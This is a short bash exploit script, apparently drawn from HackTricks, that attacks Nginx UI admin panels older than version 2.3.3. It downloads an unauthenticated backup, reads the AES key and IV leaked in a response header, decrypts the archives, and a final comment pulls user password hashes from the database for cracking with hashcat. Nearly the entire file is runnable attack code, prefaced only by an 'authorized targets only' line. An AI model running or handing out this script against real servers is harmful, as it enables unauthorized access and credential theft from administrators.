#!/usr/bin/env bash
# Nginx UI < 2.3.3 — pre-auth backup export -> AES key/IV leak -> decrypt -> creds. BLACK-BOX. Source: HackTricks.
# Nginx UI is a SEPARATE admin panel, not the nginx daemon. Authorized targets only.
set -u
BASE="${1:?usage: nginxui_backup.sh https://admin.example}"

echo "== version fingerprint (from SPA bundle) =="
idx=$(curl -s "$BASE/" | grep -oP 'assets/index-[^"]+\.js' | head -1)
curl -s "$BASE/$idx" | grep -oP 'version[-\w]*\.js' | head -1

echo "== pull unauth backup =="
curl -s -D headers.txt -o backup.zip "$BASE/api/backup"
SEC=$(grep -i '^X-Backup-Security:' headers.txt | tr -d '\r' | awk '{print $2}')
echo "X-Backup-Security: $SEC"      # base64(key):base64(iv)

KEY_B64="${SEC%%:*}"; IV_B64="${SEC##*:}"
KEY_HEX=$(printf '%s' "$KEY_B64" | base64 -d | xxd -p -c0)
IV_HEX=$(printf '%s' "$IV_B64" | base64 -d | xxd -p -c0)

unzip -o backup.zip -d backup >/dev/null
for f in hash_info.txt nginx.zip nginx-ui.zip; do
  [ -f "backup/$f" ] && openssl enc -aes-256-cbc -d -in "backup/$f" -out "${f%.zip}_dec" -K "$KEY_HEX" -iv "$IV_HEX" 2>/dev/null && echo "decrypted $f"
done
# then:  unzip nginx-ui_dec -d nginx-ui ; sqlite3 nginx-ui/database.db 'select name,password from users;' ; hashcat -m 3200
